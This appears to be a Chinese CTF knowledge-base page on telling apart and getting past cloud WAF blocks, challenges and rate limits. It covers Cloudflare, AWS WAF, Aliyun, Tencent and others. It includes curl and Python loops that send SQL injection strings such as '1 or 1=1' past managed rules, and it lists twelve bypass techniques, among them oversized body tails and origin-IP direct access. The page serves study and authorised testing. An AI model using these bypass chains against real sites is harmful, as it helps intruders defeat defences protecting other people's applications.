---
title: "CTF Web - 云 WAF 语义引擎绕过"
categories: ["web"]
topics:
  - "Cloudflare 托管规则与 Bot Score"
  - "AWS WAF 规则组与 body 检查上限"
  - "阿里云盾与腾讯云 WAF 分层"
  - "拦截页与 challenge 的区分"
  - "信誉体系与出口 IP 选择"
  - "未解析路径与协议缝隙"
signals:
  - "响应头带 cf-ray 且 body 为 Attention Required"
  - "响应头 cf-mitigated 值为 challenge"
  - "403 响应头含 x-amzn-RequestId 且无应用错误页"
  - "响应 cookie 含 acw_tc 或 acw_sc__v2"
  - "响应头 X-Sucuri-ID 或 X-Iinfo"
  - "X-Cache 值为 Error from cloudfront"
  - "同一请求换出口 IP 后状态码从 403 变 200"
load_when: "目标位于云 WAF 之后、需要区分规则命中与人机挑战，或要在托管规则下找未被检查的协议缝隙时加载"
---

# CTF Web - 云 WAF 语义引擎绕过

> **适用版本**：Cloudflare（2025–2026 线上，托管规则集持续更新）、AWS WAF v2（2024–2026 规则组版本）、阿里云 WAF 3.0、腾讯云 WAF、Imperva/Sucuri/F5 ASM 现行版本；源站基线 Nginx 1.24+、PHP 8.1–8.3、Java 17/21。
> **最后更新**：2026-12-13
> **覆盖**：三类云 WAF 的判定分层、可直接观察的拦截特征、托管规则的误报面、未被检查的协议缝隙、检测侧日志字段；不覆盖具体规则的逐条签名。
> **参考**：Cloudflare WAF/Bots 文档、AWS WAF Developer Guide、阿里云 WAF 文档、OWASP CRS 4.x、ModSecurity v3

**目录**

- [识别与 Triage](#识别与-triage)
- [核心知识点](#核心知识点)
- [攻击链与解题流程](#攻击链与解题流程)
- [常见变体与绕过](#常见变体与绕过)
- [工具与脚本模板](#工具与脚本模板)
- [易错点与验证](#易错点与验证)
- [进阶方向](#进阶方向)
- [参考来源](#参考来源)

## 识别与 Triage

云 WAF 的响应分成三类：**规则阻断**（block）、**人机挑战**（challenge）、**限速/信誉**（rate/bot）。三类的绕过成本差一个数量级，先分型再动手。

| 观察点 | 含义 | 下一步 |
| --- | --- | --- |
| `Server: cloudflare` + `cf-ray` + body 含 `Attention Required` | Cloudflare 规则阻断（1020 等） | 做语义等价改写，或找未覆盖路径 |
| `cf-mitigated: challenge` + 200/403 混合 | Managed Challenge，非规则 | 换真实浏览器或复用 `cf_clearance` |
| `cf-mitigated: block` | 明确规则阻断 | 记录 `cf-ray`，按规则面调整载荷 |
| 403 + `x-amzn-RequestId` + 极短 body | AWS WAF 默认阻断响应 | 查 `terminatingRuleId` 判断规则组 |
| 403 + `X-Cache: Error from cloudfront` | CloudFront 边缘拒绝，可能来自 WAF 或地理限制 | 先确认是否地域封禁，再谈载荷 |
| 响应带 `acw_tc` 或 `acw_sc__v2` cookie | 阿里云反爬/JS 挑战层 | 先过挑战拿 cookie，再谈规则绕过 |
| 拦截页含「腾讯云」/「天御」字样 | 腾讯云 WAF | 观察是否有验证码与频率提示 |
| `X-Iinfo` + body 含 `Incapsula incident ID` | Imperva | incident ID 可区分规则与信誉 |
| `X-Sucuri-ID` | Sucuri | 注意其 CDN 缓存，先确认回源 |
| `Server: AkamaiGHost` + body 含 `Reference #` | Akamai 边缘 | 转 HTTP/2 面或头部差异 |
| 换出口 IP 后 403 变 200 | 信誉/频率，不是规则 | 用住宅出口或降低速率 |
| 换 UA 后行为变化但 IP 不变 | UA 信誉或 Bot Score | 统一 UA 与 TLS 指纹后再试 |

关键判断：**block 是内容问题，challenge 是身份问题，rate 是节奏问题**。把 challenge 当 block 去改 payload，是最常见的浪费。

## 核心知识点

### 1. 云 WAF 的判定分层

云 WAF 通常按「托管规则 → 自定义规则 → 频率/信誉 → 人机」四段流水线判定，任一段命中即终止：

- **托管规则**：厂商维护的签名集合，等价于 CRS 的语义化版本，覆盖 OWASP Top 10、协议异常、已知 CVE 的利用形态。特点是误报低、更新快，但只看「它认识的语法」。
- **自定义规则**：用户写的表达式，常见形式是 `ip.src in {...}`、`http.request.uri.path contains "/admin"`、`http.request.body.raw matches "..."`。特点是表达式能力有限，字段覆盖不全。
- **频率与信誉**：IP/ASN/UA 信誉、Bot Score、请求速率。特点是与你发什么无关，只与「你是谁、多快」有关。
- **人机**：JS challenge、CAPTCHA、Managed Challenge。特点是需要真实浏览器环境。

绕过的方向因此有三条：让载荷落在托管规则不认识的语法里、落在自定义规则没覆盖的字段里、或者把身份做成「像人」。三条路互不替代。

### 2. Cloudflare 的可观察面

- `cf-ray`：形如 `8a1b2c3d4e5f6a7b-HKG`，末尾是边缘机房代码；同一 `cf-ray` 前缀可用来判断是否同一 POP。
- `cf-mitigated`：`challenge` 或 `block`，直接给出分型，是最省事的判据。
- `cf-connecting-ip`：回源时由 Cloudflare 注入，源站据此取真实 IP；伪造该头对外部无效，但对内部信任链有意义。
- Bot Score：1–99，分数越低越像机器人；企业版可见，常规探测只能通过「是否被挑战」间接推断。
- 请求体检查上限：默认档位约 128 KB，超出部分不进入规则匹配；企业版可调。实测方法是逐步增大 body，观察超过某个长度后同一载荷是否放行。
- `cf_clearance`：通过 challenge 后签发的 cookie，与 IP、UA、TLS 指纹绑定；换其中任一项都会失效——这正是「指纹与 UA 必须一致」的原因。

### 3. AWS WAF 的可观察面

- 结构：`WebACL` → `Rule` → `Statement`，规则组以 `AWSManagedRules*` 命名，最常命中 `AWSManagedRulesCommonRuleSet` 与 `AWSManagedRulesKnownBadInputsRuleSet`。
- 默认阻断响应是 403 且 body 很短，不带 WAF 特征头；确认靠日志字段 `terminatingRuleId`、`action`、`ruleGroupList`。
- 请求体检查默认只覆盖前 8 KB，超出部分按 `OversizeHandling` 处理，取值 `CONTINUE`（放行继续匹配后续规则）、`MATCH`（视为命中）、`NO_MATCH`（视为不命中）。默认多为 `CONTINUE`，这意味着大于 8 KB 的 body 尾部不受规则约束。
- 速率规则窗口 60/120/300/600 秒，阈值下限为 10 次；被限速时同样是 403，需靠「降低速率后恢复」来区分。
- 日志中 `httpRequest.ja3Fingerprint` 会记录 TLS 指纹，与 UA 一起用于 Bot Control 判定；伪造 UA 而不改指纹，等于自曝。

### 4. 阿里云与腾讯云的分层

- 阿里云 WAF 三件套：正则规则、语义分析引擎、频率控制。反爬层会下发 `acw_tc`（流量标记）与 `acw_sc__v2`（JS 挑战结果），两者都由前端 JS 计算，直接请求会得到一段混淆脚本而非业务响应。
- 阿里云拦截页通常返回 405 或 403 并带固定模板，页面里含请求 ID；把它与正常业务错误页对比即可分型。
- 腾讯云 WAF 对非标端口需要显式配置，未配置的端口可能直接回源；它的拦截页含「腾讯云」标识与验证码入口。此点在具体实例上差异较大，未逐版本验证，报告中应写「实测」而非断言。
- 两家都对「源站直连」缺乏防护：一旦拿到真实 IP 且源站未做 ACL，WAF 形同虚设。找真实 IP 的手段见「常见变体」第 12 条。

### 5. 托管规则的误报面

托管规则为了压低误报，会对「不确定的语法」放行。这些放行点就是稳定的绕过面：

| 构造 | 为什么容易被放行 | 适用条件 |
| --- | --- | --- |
| 超长参数（数万字符） | 规则有长度上限，超限后跳过 | 源站无同等长度限制 |
| 空字节与不可打印字符 | 解析器截断，正则匹配不到尾部 | 源站用 C 字符串处理 |
| 罕见字符集（UTF-16、GBK） | 规则按 UTF-8 解码成乱码 | 源站按声明字符集解码 |
| multipart 文件字段 | 只检查文件名不检查内容 | 上传点可执行 |
| WebSocket 升级后的帧 | 升级后不再走 HTTP 规则 | 目标有 WS 端点 |
| 大于检查上限的 body 尾部 | 超出 8 KB / 128 KB 的部分不看 | 源站会解析完整 body |
| 非标准 HTTP 方法 | 规则只覆盖 GET/POST | 框架支持 PUT/PATCH |
| 未配置的静态后缀路径 | 规则按路径白名单跳过 | 路径可路由到动态处理 |

### 6. 检测侧证据

- **Cloudflare Logpush**：`WAFAction`（block/challenge/allow）、`WAFRuleID`、`WAFRuleMessage`、`EdgeResponseStatus`、`BotScore`、`ClientRequestURI`。若 `WAFAction=challenge` 而你记录成「被 WAF 拦」，复盘会全错。
- **AWS WAF 日志**：`action`、`terminatingRuleId`、`terminatingRuleType`、`httpRequest.headers`、`httpRequest.ja3Fingerprint`、`httpRequest.uri`；`ruleGroupList[].terminatingRule.ruleId` 能定位到具体托管规则。
- **ModSecurity/CRS（自建对照）**：`[id "942100"]` 表示 libinjection 判定 SQLi，`[id "941100"]` 为 XSS，异常分累计到 `tx.inbound_anomaly_score_threshold`（默认 5）才阻断；这解释了「为什么有些载荷只是被记日志」。
- **源站侧**：Nginx `$request` 与 `$http_user_agent` 能证明请求是否真的到达源站；若 CDN 日志有、源站日志无，说明在边缘被终止。
- **响应差异取证**：同一载荷在 `curl` 与真实浏览器下结果不同，且 `cf-mitigated` 只在 curl 出现，基本可判定为人机层而非规则层。

## 攻击链与解题流程

### Step 1 指纹与分型

**目的**：确定厂商、确定是 block 还是 challenge，避免在错误层面做无用功。

**命令**：

```bash
# 一轮拿到头、体、状态码；-L 关闭以便看清第一跳
curl -sS -D /tmp/h1 -o /tmp/b1 --max-time 10 \
  -H 'User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/131.0.0.0 Safari/537.36' \
  'https://target.example/'

head -30 /tmp/h1
grep -Eio 'cloudflare|akamai|sucuri|incapsula|aliyun|tencent|cloudfront' /tmp/b1 /tmp/h1 | sort -u
```

**失败分支**：`curl: (6) Could not resolve host` 说明 DNS 层就被限制；返回 302 到验证页且 body 含 `__cf_chl`，直接归为 challenge；两次请求 `cf-ray` 的机房代码不同而结果一致，说明不是单点 POP 的策略。

### Step 2 判定边界：block 还是 challenge

**目的**：用最小变量法确认分型，而不是猜。

**命令**：

```bash
# 变量 1：换 UA；变量 2：换 IP（若有代理）；变量 3：换路径
for ua in "curl/8.5.0" "Mozilla/5.0 (X11; Linux x86_64) AppleWebKit/537.36 Chrome/131.0.0.0"; do
  echo "== $ua"
  curl -sS -o /dev/null -w '%{http_code} %{size_download}\n' -H "User-Agent: $ua" 'https://target.example/'
done
```

**失败分支**：换 UA 后从 403 变 200 但 body 是挑战页（含 `challenge-platform` 脚本），说明是 Bot Score 而非规则；换路径后 404 而不是 403，说明规则只挂在特定路径，改走未覆盖路径。

### Step 3 找未被检查的缝隙

**目的**：把攻击面从「被规则覆盖的字段」挪到「规则不看的地方」。

**命令**：

```bash
# 3a 大 body：观察超过检查上限后行为是否变化
python3 - <<'PY'
import requests
for n in (4096, 8192, 65536, 131072, 262144):
    body = "a=" + "A"*(n-2) + "&x=1%27"
    r = requests.post("https://target.example/api", data=body,
                      headers={"Content-Type":"application/x-www-form-urlencoded"}, timeout=10)
    print(n, r.status_code, len(r.content))
PY

# 3b WebSocket 升级后是否仍被规则覆盖
websocat -H 'User-Agent: Mozilla/5.0' wss://target.example/ws
```

**失败分支**：所有长度都 403，说明规则对 body 长度无上限或源站也拒；WebSocket 返回 `HTTP/1.1 403` 且无 `Upgrade` 头，说明升级请求本身被规则检查，改走非标端口或换路径。

### Step 4 语义等价改写

**目的**：在不改变后端语义的前提下，让载荷不落进托管规则的语法特征。

**命令**：

```bash
# 原形态与等价形态对照，观察是否只有其中一种被拦
for p in "1%20or%201=1" "1%20or%20true" "1%20||%201=1" "1%20or%201%20like%201"; do
  printf '%-24s ' "$p"
  curl -sS -o /dev/null -w '%{http_code}\n' "https://target.example/item?id=$p"
done
```

**失败分支**：全部 403 且响应头带 `cf-mitigated: block`，说明命中语义引擎而非签名，需换更大的语义差（如把注入放进排序参数、JSON 值、Cookie）；全部 200 但应用无差异，说明参数未参与查询，换参数名。

### Step 5 稳定化与复现

**目的**：把「一次通过」变成「可重复利用」，并留下证据链。

**命令**：

```bash
# 固定会话、固定指纹、控制速率，重复 20 次统计通过率
for i in $(seq 1 20); do
  curl -sS -b /tmp/cj -c /tmp/cj -o /dev/null -w '%{http_code} ' \
    --limit-rate 50k "https://target.example/item?id=1%20or%201=1"
  sleep 2
done; echo
```

**失败分支**：前几次 200 之后转 403，说明触发频率规则，把间隔拉长到 10 秒以上；一直 403 但手动浏览器可访问，说明 `cf_clearance` 与指纹绑定，需要用同一客户端完成挑战后复用 cookie。

## 常见变体与绕过

1. **过 Managed Challenge 后复用会话** → 适用：Cloudflare 挑战页而非规则阻断 → 与主线的差异是不改载荷，只补 `cf_clearance`，且必须保持 IP、UA、TLS 一致。
2. **住宅/移动出口切换** → 适用：IP 信誉或 ASN 被标记 → 差异是请求内容完全合法，只是身份换了。
3. **UA 与 TLS 指纹对齐** → 适用：Bot Score 判定 → 差异是让「声明」与「实际」一致，需配合 uTLS 或 curl_cffi。
4. **WebSocket 帧承载** → 适用：有 WS 端点 → 差异是升级后不再经过 HTTP 规则，载荷以帧形式传输。
5. **非标端口回源** → 适用：WAF 只监听 80/443 → 差异是绕过整个边缘，直接打源站端口。
6. **超大 body 尾部** → 适用：检查上限 8 KB（AWS）或 128 KB（Cloudflare）→ 差异是攻击串放在阈值之后。
7. **multipart 文件字段** → 适用：上传接口 → 差异是内容不被规则解析，只在文件名上被检查。
8. **静态后缀伪装** → 适用：规则按路径白名单跳过 → 差异是 `/api/x.js` 实际路由到动态处理器。
9. **罕见字符集声明** → 适用：规则按 UTF-8 解码 → 差异是声明 UTF-16 让规则读到乱码。
10. **HTTP 方法切换**（PUT/PATCH/DELETE）→ 适用：规则只覆盖 GET/POST → 差异是同一路由不同方法走不同规则集。
11. **参数污染（HPP）** → 适用：规则取首值、框架取末值 → 差异是把恶意值放第二份。
12. **源站 IP 直连** → 适用：源站未做 ACL → 差异是完全不经过 WAF；找 IP 靠历史 DNS、证书 SAN、邮件头、第三方测绘数据。

## 工具与脚本模板

- **curl**：`-D` 拿头，`-w '%{http_code} %{size_download}'` 做批量对照，`--limit-rate` 控速避开频率规则。
- **wafw00f**：`wafw00f -a https://target/`，给出厂商列表与置信度，只作线索。
- **whatweb**：`whatweb -a 3 https://target/`，从 cookie 名、错误页、JS 路径推断组件。
- **nmap NSE**：`nmap --script http-waf-detect,http-waf-fingerprint -p 80,443 target`，适合批量资产。
- **nuclei**：`-t http/technologies/` 与 `http/misconfiguration/` 下的 WAF 指纹模板，`-rl` 限速避免触发挑战。
- **ffuf**：`-H` 批量换头、`-rate` 控速、`-mc all` 保留 403 以便统计命中率。
- **cloudscraper**（Python）：处理旧版 JS challenge，对 Managed Challenge 已基本无效，注意版本。
- **curl_cffi**：`impersonate="chrome"` 复刻浏览器 TLS/HTTP2 指纹，是当前最省事的「看起来像浏览器」方案。
- **Playwright**：真实 Chromium 过 challenge，`page.context().storage_state()` 导出 cookie 供后续复用。
- **websocat**：`websocat -H '...' wss://target/ws`，验证 WS 路径是否被规则覆盖。
- **mitmproxy**：`--mode upstream:` 做中间人改写，便于批量验证等价载荷。
- **分类脚本**（下附）：一次请求给出厂商、分型与证据，减少人工比对。

```python
#!/usr/bin/env python3
# 用法: python3 waf_classify.py https://target.example/
# 说明: 单次 GET，按响应头/体特征给出厂商与分型（block / challenge / rate / unknown）。
#       仅做被动观察，不发攻击载荷；I/O 为标准输出。
import re, sys, requests

URL = sys.argv[1]
UA = ("Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 "
      "(KHTML, like Gecko) Chrome/131.0.0.0 Safari/537.36")
r = requests.get(URL, headers={"User-Agent": UA}, timeout=15, allow_redirects=False)
h, body = r.headers, r.text[:200000].lower()

def has(*keys):
    return any(k.lower() in {k2.lower() for k2 in h} for k in keys)

vendor, evidence = "unknown", []
if "cf-ray" in {k.lower() for k in h}:
    vendor = "cloudflare"; evidence.append("cf-ray=" + h.get("cf-ray", ""))
elif "x-amzn-requestid" in {k.lower() for k in h} or "x-amz-apigw-id" in {k.lower() for k in h}:
    vendor = "aws-waf"; evidence.append("amzn request id")
elif "x-sucuri-id" in {k.lower() for k in h}:
    vendor = "sucuri"; evidence.append("X-Sucuri-ID")
elif "x-iinfo" in {k.lower() for k in h} or "incapsula incident id" in body:
    vendor = "imperva"; evidence.append("X-Iinfo / incident id")
elif "acw_tc" in str(r.cookies) or "acw_sc__v2" in str(r.cookies):
    vendor = "aliyun-waf"; evidence.append("acw cookie")
elif "akamaighost" in h.get("Server", "").lower():
    vendor = "akamai"; evidence.append("Server: AkamaiGHost")
elif "error from cloudfront" in h.get("X-Cache", "").lower():
    vendor = "cloudfront"; evidence.append("X-Cache: Error from cloudfront")

# 分型：challenge 与 block 的处理成本差一个数量级，必须分开
action = "allow"
mitigated = h.get("cf-mitigated", "").lower()
if mitigated == "challenge" or "__cf_chl" in body or "challenge-platform" in body:
    action = "challenge"
elif mitigated == "block" or r.status_code in (403, 405):
    action = "block"
elif r.status_code == 429 or "too many requests" in body:
    action = "rate"
elif r.status_code >= 500:
    action = "upstream-error"

print(f"url      = {URL}")
print(f"status   = {r.status_code}")
print(f"vendor   = {vendor}   evidence={evidence}")
print(f"action   = {action}")
print(f"server   = {h.get('Server', '-')}")
print(f"len(body)= {len(r.content)}")
```

## 易错点与验证

| 易错点 | 现象 | 验证方法 |
| --- | --- | --- |
| 把 challenge 当 block 处理 | 改多少次载荷都还是同一页 | 看 `cf-mitigated` 与 body 是否含 `challenge-platform` |
| 认为 403 一定是 WAF | 应用自身也可能回 403 | 对比正常业务错误页的模板与 `Server` 头 |
| 用 `curl` 的默认 UA 就下结论 | 不同 UA 结果不同 | 同 IP 同路径只改 UA 跑三次 |
| 忽略 body 检查上限 | 小载荷被拦、大载荷反而通过 | 逐步增大 body，找行为拐点 |
| 复用 cookie 时换了 IP | 刚拿到的 `cf_clearance` 立刻失效 | 同一会话内保持出口 IP 与 UA 不变 |
| 把限速当成规则 | 等待后自动恢复 | 降低速率到 1 次/10 秒复测 |
| 忽略 CloudFront 的地域封禁 | 403 与载荷无关 | 换区域出口，比较 `X-Cache` |
| 忽略源站直连 | WAF 上一切正常，源站裸奔 | 用证书 SAN、历史 DNS 找源站 IP 并直连 |

## 进阶方向

1. **规则集逆向**：以 CRS 为参照，逐条对照 Cloudflare 托管规则的行为差异，建立「哪种语法被语义引擎吃掉」的对照表。
2. **Bot 判定工程**：研究 Bot Score 的输入（JA3/JA4、h2 指纹、行为时序、UA 一致性），把「过 WAF」做成端到端可复现的客户端工程。
3. **边缘与源站的协议缝隙**：非标端口、WebSocket、gRPC、HTTP/3 各自有独立的策略覆盖情况，值得逐项建表。
4. **日志驱动的复盘方法**：拿到 WAF 日志后，按 `terminatingRuleId` 聚类失败样本，比人工猜规则快一个数量级。
5. **合规边界**：云 WAF 的绕过研究要在自有资产或授权靶场进行，公开报告里避免贴出可直接复用的绕过链。

## 参考来源

- [AWS WAF Developer Guide](https://docs.aws.amazon.com/waf/latest/developerguide/what-is-aws-waf.html) （访问于 2026-12-13）
- [AWS WAF 托管规则组列表](https://docs.aws.amazon.com/waf/latest/developerguide/aws-managed-rule-groups-list.html) （访问于 2026-12-13）
- [Cloudflare WAF 托管规则](https://developers.cloudflare.com/waf/managed-rules/) （访问于 2026-12-13）
- [Cloudflare Bot Management](https://developers.cloudflare.com/bots/) （访问于 2026-12-13）
- [Alibaba Cloud Web Application Firewall 文档](https://www.alibabacloud.com/help/en/waf) （访问于 2026-12-13）
- [腾讯云 Web 应用防火墙文档](https://cloud.tencent.com/document/product/627) （访问于 2026-12-13）
- [OWASP Core Rule Set](https://github.com/coreruleset/coreruleset) （访问于 2026-12-13）
- [ModSecurity v3](https://github.com/owasp-modsecurity/ModSecurity) （访问于 2026-12-13）
- [Sucuri 文档中心](https://docs.sucuri.net/) （访问于 2026-12-13）
